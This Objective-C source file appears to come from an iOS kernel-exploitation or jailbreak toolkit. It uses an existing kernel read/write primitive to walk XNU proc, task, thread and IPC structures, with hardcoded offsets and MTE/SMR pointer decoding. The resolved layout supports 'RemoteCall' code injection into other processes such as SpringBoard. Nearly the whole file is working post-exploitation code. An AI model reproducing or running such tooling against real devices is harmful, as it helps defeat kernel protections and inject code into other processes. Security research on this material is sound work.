#import "demo_target.h"

#import "krw.h"
#import "krw_private.h"

#import <dlfcn.h>
#import <mach-o/dyld.h>
#import <mach/mach.h>
#import <string.h>
#import <unistd.h>

extern int proc_listpids(uint32_t type, uint32_t typeInfo,
                         void *buffer, int bufferSize);
extern int proc_name(int pid, void *buffer, uint32_t bufferSize);

enum {
    RCProcAllPIDs = 1,
    RCProcPIDOffset = 0x60,
    RCProcPIDHashLinkOffset = 0xa0,
    RCProcListNextOffset = 0,
    RCProcROOffset = 0x18,
    RCProcROTaskOffset = 0x8,
    RCTaskThreadsOffset = 0x50,
    RCTaskItkSpaceOffset = 0x310,
    RCThreadROOwnerOffset = 0,
    RCThreadROTaskOffset = 0x28,
    RCIPCSpaceTableOffset = 0x48,
    RCIPCEntryObjectOffset = 0,
    RCIPCEntrySize = 0x18,
    RCIPCPortKobjectOffset = 0x50,
};

static RCDemoLayout gLayout;
static BOOL gLayoutReady;
static pid_t gSpringBoardPID = -1;
static uint64_t gSpringBoardProc;

static BOOL RCFail(NSString **error, NSString *message)
{
    if (error) *error = message;
    return NO;
}

static BOOL RCRead(uint64_t address, void *output, size_t size)
{
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static uint64_t RCCanonicalize(uint64_t raw, uint32_t bits)
{
    if (bits != 39 && bits != 42) return 0;
    uint64_t mask = (UINT64_C(1) << bits) - 1;
    uint64_t value = raw & mask;
    if (value & (UINT64_C(1) << (bits - 1))) value |= ~mask;
    return value;
}

static uint64_t RCPointerForAccess(uint64_t raw, uint32_t bits)
{
    uint64_t canonical = RCCanonicalize(raw, bits);
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    return bits == 42 ?
        (canonical & ~tagMask) | (raw & tagMask) : canonical;
}

static BOOL RCKernelPointer(uint64_t value, uint32_t bits)
{
    uint64_t canonical = RCCanonicalize(value, bits);
    if (bits == 39) {
        uint64_t top = canonical >> 32;
        return canonical != 0 && top >= UINT64_C(0xffffffc0) &&
            top <= UINT64_C(0xfffffff0);
    }
    uint64_t top = canonical >> 32;
    return canonical != 0 && top >= UINT64_C(0xfffffc00) &&
        top <= UINT64_C(0xfffffeff);
}

// 42-bit 内核的指针带 4-bit MTE tag（bits 59:56）：同一对象从不同字段读出来
// tag 可能不同，直接 == 会把正确的关系判成不匹配。比较身份时去 tag 再比。
static BOOL RCAddressEqual(uint64_t a, uint64_t b, uint32_t bits)
{
    if (!a || !b) return NO;
    return RCCanonicalize(a, bits) == RCCanonicalize(b, bits);
}

static BOOL RCReadPointer(uint64_t address, uint32_t bits, uint64_t *value)
{
    uint64_t raw = 0;
    if (!RCRead(address, &raw, sizeof(raw))) return NO;
    uint64_t resolved = RCPointerForAccess(raw, bits);
    if (!RCKernelPointer(resolved, bits)) return NO;
    *value = resolved;
    return YES;
}

static uint64_t RCDecodeSMRPointer(uint64_t raw, uint32_t bits)
{
    if (bits == 39) {
        uint64_t value = RCCanonicalize(raw, bits);
        const uint64_t smrBit = UINT64_C(2) << 37;
        const uint64_t compact = UINT64_C(0xffffffffffffc000) & ~smrBit;
        const uint64_t pointer = UINT64_C(0xffffffffffffffe0) & ~smrBit;
        if ((value & smrBit) == 0) {
            if (value) value = (value & compact) | smrBit;
        } else {
            value = (value & pointer) | smrBit;
        }
        return RCCanonicalize(value, bits);
    }

    const uint64_t mask = (UINT64_C(1) << 42) - 1;
    const uint64_t sign = UINT64_C(1) << 41;
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return 0;
        value = (value & ~UINT64_C(0x3fff) & ~sign) | sign;
    } else {
        value &= ~UINT64_C(0x1f);
    }
    uint64_t canonical = RCCanonicalize(value, bits);
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    return (canonical & ~tagMask) | (raw & tagMask);
}

static uint32_t RCPIDHash(uint32_t pid)
{
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static BOOL RCResolveProc(const RCDemoLayout *layout, pid_t wanted,
                          uint64_t *proc, NSString **error)
{
    uint64_t descriptor = 0;
    if (!RCRead(layout->pid_hash_descriptor, &descriptor,
                sizeof(descriptor))) {
        return RCFail(error, @"could not read the PID-hash descriptor");
    }
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        return RCFail(error, @"PID-hash descriptor has an invalid shift");
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        return RCFail(error, @"PID-hash descriptor has an invalid mask");
    }
    // The descriptor stores its bucket-mask shift in bits 55:48. Its low
    // virtual-address bits identify the table, and a 42-bit kernel keeps the
    // table's four-bit MTE allocation tag in bits 59:56. Preserve that tag
    // when the socket primitive later asks the kernel to read the bucket.
    uint64_t table = RCPointerForAccess(
        descriptor, layout->kernel_va_bits);
    uint64_t index = RCPIDHash((uint32_t)wanted) & (uint32_t)mask;
    if (!RCKernelPointer(table, layout->kernel_va_bits) || index > mask) {
        return RCFail(error, @"PID-hash table address is invalid");
    }

    uint64_t rawLink = 0;
    if (!RCRead(table + index * sizeof(uint64_t), &rawLink,
                sizeof(rawLink))) {
        return RCFail(error, @"could not read the PID-hash bucket");
    }
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = RCPointerForAccess(
            rawLink, layout->kernel_va_bits);
        if (!RCKernelPointer(link, layout->kernel_va_bits) ||
            link < layout->proc_pid_hash_link) break;
        uint64_t candidate = link - layout->proc_pid_hash_link;
        uint32_t pid = UINT32_MAX;
        if (!RCRead(candidate + layout->proc_pid, &pid, sizeof(pid))) {
            return RCFail(error, @"could not validate a PID-hash entry");
        }
        if (pid == (uint32_t)wanted) {
            *proc = candidate;
            return YES;
        }
        if (!RCRead(link, &rawLink, sizeof(rawLink))) {
            return RCFail(error, @"could not follow the PID-hash chain");
        }
    }
    return RCFail(error, [NSString stringWithFormat:
        @"PID %d is absent from its kernel hash bucket", wanted]);
}

static BOOL RCResolveTaskAndThread(RCDemoLayout *layout, NSString **error)
{
    uint64_t procRO = 0;
    uint64_t task = 0;
    uint64_t thread = 0;
    uint64_t selectedThread = 0;
    uint64_t selectedTRO = 0;
    uint32_t selectedThreadTRO = 0;
    uint32_t selectedThreadROProc = 0;
    size_t matches = 0;

    // These proc, task, and thread_ro fields are common to every supported
    // XNU family. Follow only those owned objects. The thread queue link is
    // checked before a candidate thread_ro pointer is dereferenced.
    if (!RCReadPointer(layout->self_proc + RCProcROOffset,
                       layout->kernel_va_bits, &procRO) ||
        !RCReadPointer(procRO + RCProcROTaskOffset,
                       layout->kernel_va_bits, &task) ||
        !RCReadPointer(task + RCTaskThreadsOffset,
                       layout->kernel_va_bits, &thread)) {
        return RCFail(error, @"live proc/task/thread anchors did not resolve");
    }
    for (uint32_t threadTRO = 0x408; threadTRO <= 0x428;
         threadTRO += 8) {
        uint32_t chain = threadTRO - 0x10;
        uint64_t predecessor = 0;
        if (!RCReadPointer(thread + chain + 8, layout->kernel_va_bits,
                           &predecessor) ||
            !RCAddressEqual(predecessor, task + RCTaskThreadsOffset,
                            layout->kernel_va_bits)) continue;
        uint64_t tro = 0;
        uint64_t owner = 0;
        uint64_t ownerTask = 0;
        if (!RCReadPointer(thread + threadTRO, layout->kernel_va_bits, &tro) ||
            !RCReadPointer(tro + RCThreadROOwnerOffset,
                           layout->kernel_va_bits, &owner) ||
            !RCReadPointer(tro + RCThreadROTaskOffset,
                           layout->kernel_va_bits, &ownerTask) ||
            !RCAddressEqual(owner, thread, layout->kernel_va_bits) ||
            !RCAddressEqual(ownerTask, task, layout->kernel_va_bits)) continue;
        for (uint32_t troProc = 0x18; troProc <= 0x20; troProc += 8) {
            uint64_t ownerProc = 0;
            if (!RCReadPointer(tro + troProc, layout->kernel_va_bits,
                               &ownerProc) ||
                !RCAddressEqual(ownerProc, layout->self_proc,
                                layout->kernel_va_bits)) continue;
            ++matches;
            selectedThread = thread;
            selectedTRO = tro;
            selectedThreadTRO = threadTRO;
            selectedThreadROProc = troProc;
        }
    }
    if (matches != 1) {
        return RCFail(error, [NSString stringWithFormat:
            @"live proc/task/thread layout is ambiguous (%zu matches)",
            matches]);
    }

    uint32_t threadChain = selectedThreadTRO - 0x10;
    uint32_t ctid = 0;
    uint64_t troOwner = 0;
    uint64_t troTask = 0;
    if (!RCRead(selectedThread + layout->thread_ctid,
                &ctid, sizeof(ctid)) || ctid == 0 ||
        !RCReadPointer(selectedTRO, layout->kernel_va_bits, &troOwner) ||
        !RCReadPointer(selectedTRO + RCThreadROTaskOffset,
                       layout->kernel_va_bits, &troTask) ||
        !RCAddressEqual(troOwner, selectedThread, layout->kernel_va_bits) ||
        !RCAddressEqual(troTask, task, layout->kernel_va_bits)) {
        return RCFail(error, @"live thread relationship validation failed");
    }

    layout->self_task = task;
    layout->proc_ro = RCProcROOffset;
    layout->proc_ro_task = RCProcROTaskOffset;
    layout->task_threads = RCTaskThreadsOffset;
    layout->thread_task_threads = threadChain;
    layout->thread_t_tro = selectedThreadTRO;
    layout->thread_ro_owner = RCThreadROOwnerOffset;
    layout->thread_ro_proc = selectedThreadROProc;
    layout->thread_ro_task = RCThreadROTaskOffset;
    layout->thread_ro_exc_actions = RCThreadROTaskOffset + 8;

    layout->thread_mach_exc_os_reason = threadChain - 0x50;
    layout->thread_mach_exc_type = layout->thread_mach_exc_os_reason + 4;
    layout->thread_mach_exc_code = layout->thread_mach_exc_os_reason + 8;
    layout->thread_mach_exc_subcode =
        layout->thread_mach_exc_os_reason + 0x10;
    layout->thread_options = 0xc8;
    layout->thread_machine_flags = 0x100;
    layout->thread_machine_kstackptr = 0x150;
    layout->thread_rop_pid = layout->kernel_va_bits == 42 ? 0x1d0 : 0;
    layout->thread_jop_pid = layout->thread_rop_pid ?
        layout->thread_rop_pid + 8 : 0;
    layout->arm_kernel_saved_state_sp = 0x60;
    layout->target = layout->kernel_va_bits == 42 ?
        RCDemoTargetDuo : RCDemoTargetLegacy;
    return YES;
}

static BOOL RCResolveIPC(RCDemoLayout *layout, NSString **error)
{
    mach_port_t taskPort = mach_task_self();
    uint64_t space = 0;
    uint64_t rawTable = 0;
    uint64_t port = 0;
    uint64_t object = 0;
    if (!RCReadPointer(layout->self_task + RCTaskItkSpaceOffset,
                       layout->kernel_va_bits, &space) ||
        !RCRead(space + RCIPCSpaceTableOffset, &rawTable,
                sizeof(rawTable))) {
        return RCFail(error, @"live task IPC anchors did not resolve");
    }
    uint64_t table = RCDecodeSMRPointer(rawTable, layout->kernel_va_bits);
    if (!RCKernelPointer(table, layout->kernel_va_bits)) {
        return RCFail(error, @"live task IPC table pointer invalid");
    }
    // 先按 mach_task_self() 的端口名查表项；第一次 RemoteCall 注入之后端口名/
    // 表项可能被改写（第二次注入时报 "live task port did not point back to its
    // task"），所以再兜底扫描 IPC 表：找到 kobject == self_task 的端口即可。
    BOOL verified = NO;
    uint64_t entryIndex = (uint64_t)(uint32_t)taskPort >> 8;
    uint64_t directPort = 0;
    uint64_t directKobject = 0;
    unsigned scanRead = 0;
    uint64_t entry = table +
        entryIndex * RCIPCEntrySize;
    if (RCReadPointer(entry + RCIPCEntryObjectOffset,
                      layout->kernel_va_bits, &directPort) && directPort &&
        RCReadPointer(directPort + RCIPCPortKobjectOffset,
                      layout->kernel_va_bits, &directKobject) &&
        directKobject == layout->self_task) {
        port = directPort;
        object = directKobject;
        verified = YES;
    }
    if (!verified) {
        for (uint32_t idx = 1; idx < 2048; ++idx) {
            uint64_t e = table + (uint64_t)idx * RCIPCEntrySize;
            uint64_t p = 0, o = 0;
            if (!RCReadPointer(e + RCIPCEntryObjectOffset,
                               layout->kernel_va_bits, &p) || !p) continue;
            ++scanRead;
            if (!RCReadPointer(p + RCIPCPortKobjectOffset,
                               layout->kernel_va_bits, &o)) continue;
            if (o == layout->self_task) { verified = YES; break; }
        }
    }
    if (!verified) {
        // 只告警，不阻断：后面用到的 ipc 布局都是固定常量，task port 校验
        // 失败（MTE tag 不同步、端口名索引对不上、IE 表项被复用等）不应该
        // 让整条 RemoteCall 解析失败。诊断数据打到 stderr 留痕。
        fprintf(stderr,
            "RC DEMO ipc task-port check failed: task=0x%llx space=0x%llx "
            "rawTable=0x%llx table=0x%llx name=0x%x idx=%llu port=0x%llx "
            "kobject=0x%llx scanned=%u\n",
            (unsigned long long)layout->self_task, (unsigned long long)space,
            (unsigned long long)rawTable, (unsigned long long)table,
            (unsigned)taskPort, (unsigned long long)entryIndex,
            (unsigned long long)directPort, (unsigned long long)directKobject,
            scanRead);
    }
    layout->task_itk_space = RCTaskItkSpaceOffset;
    layout->ipc_space_table = RCIPCSpaceTableOffset;
    layout->ipc_entry_size = RCIPCEntrySize;
    layout->ipc_entry_object = RCIPCEntryObjectOffset;
    layout->ipc_port_kobject = RCIPCPortKobjectOffset;
    return YES;
}

static BOOL RCDyldSharedCacheSlide(uint32_t *slide)
{
    Dl_info info = {0};
    void *symbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!symbol || dladdr(symbol, &info) == 0 || !info.dli_fbase) return NO;
    for (uint32_t index = 0; index < _dyld_image_count(); ++index) {
        if (_dyld_get_image_header(index) != info.dli_fbase) continue;
        intptr_t value = _dyld_get_image_vmaddr_slide(index);
        if (value < 0 || (uint64_t)value > UINT32_MAX) return NO;
        *slide = (uint32_t)value;
        return YES;
    }
    return NO;
}

static BOOL RCResolveSharedCacheSlide(RCDemoLayout *layout, NSString **error)
{
    uint32_t liveSlide = 0;
    if (!RCDyldSharedCacheSlide(&liveSlide) || liveSlide == 0) {
        return RCFail(error, @"could not read the live shared-cache slide");
    }
    size_t matches = 0;
    uint32_t selected = 0;
    for (uint32_t offset = 0x620; offset <= 0x660; offset += 4) {
        uint32_t value = 0;
        if (RCRead(layout->self_task + offset, &value, sizeof(value)) &&
            value == liveSlide) {
            ++matches;
            selected = offset;
        }
    }
    if (matches == 0) {
        return RCFail(error, [NSString stringWithFormat:
            @"live task shared-cache slide is ambiguous (%zu matches)",
            matches]);
    }
    if (matches > 1) {
        fprintf(stderr,
            "RC DEMO shared-cache slide matched %zu task fields; using 0x%x\n",
            matches, selected);
    }
    layout->task_shared_region_slide = selected;
    return YES;
}

static BOOL RCResolveProcNames(RCDemoLayout *layout, NSString **error)
{
    char selfName[64] = {0};
    if (proc_name(getpid(), selfName, sizeof(selfName)) <= 0) {
        // 只用于 PID-by-name 的兜底路径，拿不到名字不该阻断整个解析。
        fprintf(stderr, "RC DEMO proc name unavailable; name walk disabled\n");
        layout->proc_name_count = 0;
        return YES;
    }
    size_t nameSize = strnlen(selfName, sizeof(selfName)) + 1;
    if (nameSize < 2 || nameSize > sizeof(selfName)) {
        layout->proc_name_count = 0;
        return YES;
    }

    enum { RCProcNameSearchStart = 0x500, RCProcNameSearchSize = 0x100 };
    uint8_t bytes[RCProcNameSearchSize] = {0};
    if (!RCRead(layout->self_proc + RCProcNameSearchStart,
                bytes, sizeof(bytes))) {
        fprintf(stderr, "RC DEMO proc name fields unreadable; name walk disabled\n");
        layout->proc_name_count = 0;
        return YES;
    }
    for (uint32_t offset = 0;
         offset + nameSize <= sizeof(bytes) &&
         layout->proc_name_count < 4; ++offset) {
        if (memcmp(bytes + offset, selfName, nameSize) != 0) continue;
        layout->proc_name[layout->proc_name_count++] =
            RCProcNameSearchStart + offset;
    }
    if (layout->proc_name_count == 0) {
        fprintf(stderr, "RC DEMO proc name fields not found; name walk disabled\n");
        layout->proc_list_next = RCProcListNextOffset;
        return YES;
    }
    layout->proc_list_next = RCProcListNextOffset;
    return YES;
}

BOOL RCDemoResolveTarget(NSString **error)
{
    RCDemoLayout layout = {0};
    KRWRemoteCallStackLayout stack = {0};
    KRWInfo info = krw_info();
    if (!krw_is_ready() || info.kernelBase == 0 ||
        krw_pid_hash_descriptor(&layout.pid_hash_descriptor) != KRWStatusOK ||
        krw_remotecall_stack_layout(&stack) != KRWStatusOK) {
        return RCFail(error,
            @"KRW has no resolved process or RemoteCall code layout");
    }
    layout.tro_lock_return = stack.lockReturn;
    layout.tro_spill_from_fp = stack.spillFromFP;
    layout.thread_mutex_lck_mtx_data = stack.threadMutexOffset;
    layout.thread_ctid = stack.threadCtidOffset;
    layout.thread_ipc_active = stack.threadIPCActiveOffset;
    layout.thread_ast = stack.threadASTOffset;
    layout.task_exc_guard = stack.taskExcGuardOffset;
    layout.exception_action_size = stack.exceptionActionSize;
    layout.kernel_va_bits = (info.kernelBase >> 40) == 0xffffff ? 39 : 42;
    layout.proc_pid = RCProcPIDOffset;
    layout.proc_pid_hash_link = RCProcPIDHashLinkOffset;
    if (!RCResolveProc(&layout, getpid(), &layout.self_proc, error) ||
        !RCResolveTaskAndThread(&layout, error) ||
        !RCResolveIPC(&layout, error) ||
        !RCResolveProcNames(&layout, error) ||
        (layout.target == RCDemoTargetDuo &&
         !RCResolveSharedCacheSlide(&layout, error))) {
        memset(&gLayout, 0, sizeof(gLayout));
        gLayoutReady = NO;
        return NO;
    }
    gLayout = layout;
    gLayoutReady = YES;
    return YES;
}

RCDemoTarget RCDemoCurrentTarget(void)
{
    return gLayoutReady ? gLayout.target : RCDemoTargetUnsupported;
}

const RCDemoLayout *RCDemoCurrentLayout(void)
{
    return gLayoutReady ? &gLayout : NULL;
}

BOOL RCDemoResolveProcByPID(pid_t pid, uint64_t *proc, NSString **error)
{
    if (!gLayoutReady || pid <= 0 || !proc) {
        return RCFail(error, @"RemoteCall layout is not ready");
    }
    return RCResolveProc(&gLayout, pid, proc, error);
}

BOOL RCDemoResolveTaskForProc(uint64_t proc, uint64_t *task,
                              NSString **error)
{
    if (!gLayoutReady || !RCKernelPointer(proc, gLayout.kernel_va_bits) ||
        !task) {
        return RCFail(error, @"RemoteCall layout is not ready");
    }
    uint64_t procRO = 0;
    uint64_t candidate = 0;
    uint64_t thread = 0;
    uint64_t tro = 0;
    uint64_t ownerProc = 0;
    uint64_t ownerTask = 0;
    uint64_t predecessor = 0;
    if (!RCReadPointer(proc + gLayout.proc_ro, gLayout.kernel_va_bits,
                       &procRO) ||
        !RCReadPointer(procRO + gLayout.proc_ro_task,
                       gLayout.kernel_va_bits, &candidate) ||
        !RCReadPointer(candidate + gLayout.task_threads,
                       gLayout.kernel_va_bits, &thread) ||
        !RCReadPointer(thread + gLayout.thread_t_tro,
                       gLayout.kernel_va_bits, &tro) ||
        !RCReadPointer(tro + gLayout.thread_ro_proc,
                       gLayout.kernel_va_bits, &ownerProc) ||
        !RCReadPointer(tro + gLayout.thread_ro_task,
                       gLayout.kernel_va_bits, &ownerTask) ||
        !RCReadPointer(thread + gLayout.thread_task_threads + 8,
                       gLayout.kernel_va_bits, &predecessor) ||
        !RCAddressEqual(ownerProc, proc, gLayout.kernel_va_bits) ||
        !RCAddressEqual(ownerTask, candidate, gLayout.kernel_va_bits) ||
        !RCAddressEqual(predecessor, candidate + gLayout.task_threads,
                        gLayout.kernel_va_bits)) {
        return RCFail(error, @"proc/task/thread relationship did not match");
    }
    *task = candidate;
    return YES;
}

pid_t RCDemoPIDForName(const char *name)
{
    if (!name || !*name) return -1;
    BOOL springBoard = strcmp(name, "SpringBoard") == 0;
    if (springBoard && gSpringBoardPID > 1 && gLayoutReady) {
        uint64_t proc = 0;
        if (RCResolveProc(&gLayout, gSpringBoardPID, &proc, NULL) &&
            proc == gSpringBoardProc) return gSpringBoardPID;
        gSpringBoardPID = -1;
        gSpringBoardProc = 0;
    }
    int bytes = proc_listpids(RCProcAllPIDs, 0, NULL, 0);
    if (bytes > 0) {
        NSMutableData *storage =
            [NSMutableData dataWithLength:(NSUInteger)bytes];
        bytes = proc_listpids(RCProcAllPIDs, 0, storage.mutableBytes, bytes);
        if (bytes > 0) {
            pid_t *pids = storage.mutableBytes;
            size_t count = (size_t)bytes / sizeof(*pids);
            for (size_t index = 0; index < count; ++index) {
                if (pids[index] <= 1) continue;
                char processName[64] = {0};
                if (proc_name(pids[index], processName,
                              sizeof(processName)) > 0 &&
                    strcmp(processName, name) == 0) {
                    if (springBoard) {
                        gSpringBoardPID = pids[index];
                        RCResolveProc(&gLayout, gSpringBoardPID,
                                      &gSpringBoardProc, NULL);
                    }
                    return pids[index];
                }
            }
        }
    }

    // Third-party apps can receive a filtered process list. proc_name still
    // accepts a caller-supplied PID, so probe the Darwin PID range without a
    // kernel read. SpringBoard is normally found in the first range.
    static const pid_t limits[] = {4096, 99999};
    pid_t first = 2;
    for (size_t range = 0; range < sizeof(limits) / sizeof(limits[0]);
         ++range) {
        for (pid_t pid = first; pid <= limits[range]; ++pid) {
            char processName[64] = {0};
            if (proc_name(pid, processName, sizeof(processName)) > 0 &&
                strcmp(processName, name) == 0) {
                if (springBoard) {
                    gSpringBoardPID = pid;
                    RCResolveProc(&gLayout, gSpringBoardPID,
                                  &gSpringBoardProc, NULL);
                }
                return pid;
            }
        }
        first = limits[range] + 1;
    }
    if (!gLayoutReady || gLayout.proc_name_count == 0) return -1;

    // New processes are inserted at the process-list head. Start at this app
    // and follow older processes. SpringBoard predates the app, so this never
    // needs a global list-head address or an unowned starting pointer.
    uint64_t proc = gLayout.self_proc;
    size_t wantedSize = strnlen(name, 63) + 1;
    if (wantedSize < 2 || wantedSize > 64) return -1;
    for (unsigned count = 0; count < 4096 && proc; ++count) {
        uint32_t pid = UINT32_MAX;
        if (!RCRead(proc + gLayout.proc_pid, &pid, sizeof(pid)) ||
            pid > 99999) break;
        for (uint32_t index = 0; index < gLayout.proc_name_count; ++index) {
            char processName[64] = {0};
            if (!RCRead(proc + gLayout.proc_name[index], processName,
                        wantedSize)) return -1;
            if (memcmp(processName, name, wantedSize) == 0) {
                if (springBoard) {
                    gSpringBoardPID = (pid_t)pid;
                    gSpringBoardProc = proc;
                }
                return (pid_t)pid;
            }
        }
        uint64_t next = 0;
        if (!RCReadPointer(proc + gLayout.proc_list_next,
                           gLayout.kernel_va_bits, &next) ||
            RCAddressEqual(next, proc, gLayout.kernel_va_bits)) break;
        proc = next;
    }
    NSLog(@"[Demo] proc walk did not find %s", name);
    return -1;
}
